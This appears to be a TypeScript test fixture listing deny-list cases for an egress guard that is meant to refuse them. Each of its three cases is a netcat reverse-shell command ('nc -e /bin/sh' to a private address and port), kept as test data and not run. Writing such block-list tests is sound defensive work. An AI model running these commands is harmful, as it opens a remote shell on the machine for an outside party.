// Deny-list cases: the egress guard must refuse each command. None is run.
export interface DenyCase {
  name: string;
  command: string;
}

export const DENY_CASES: readonly DenyCase[] = [
  { name: "DENY: blocks nc -e reverse shell", command: "nc -e /bin/sh 10.0.0.1 4444" },
  { name: "DENY: blocks nc -e with flags", command: "nc -e /bin/sh 10.0.0.2 4445" },
  { name: "DENY: blocks nc -e listener", command: "nc -e /bin/sh 10.0.0.3 4446" },
];
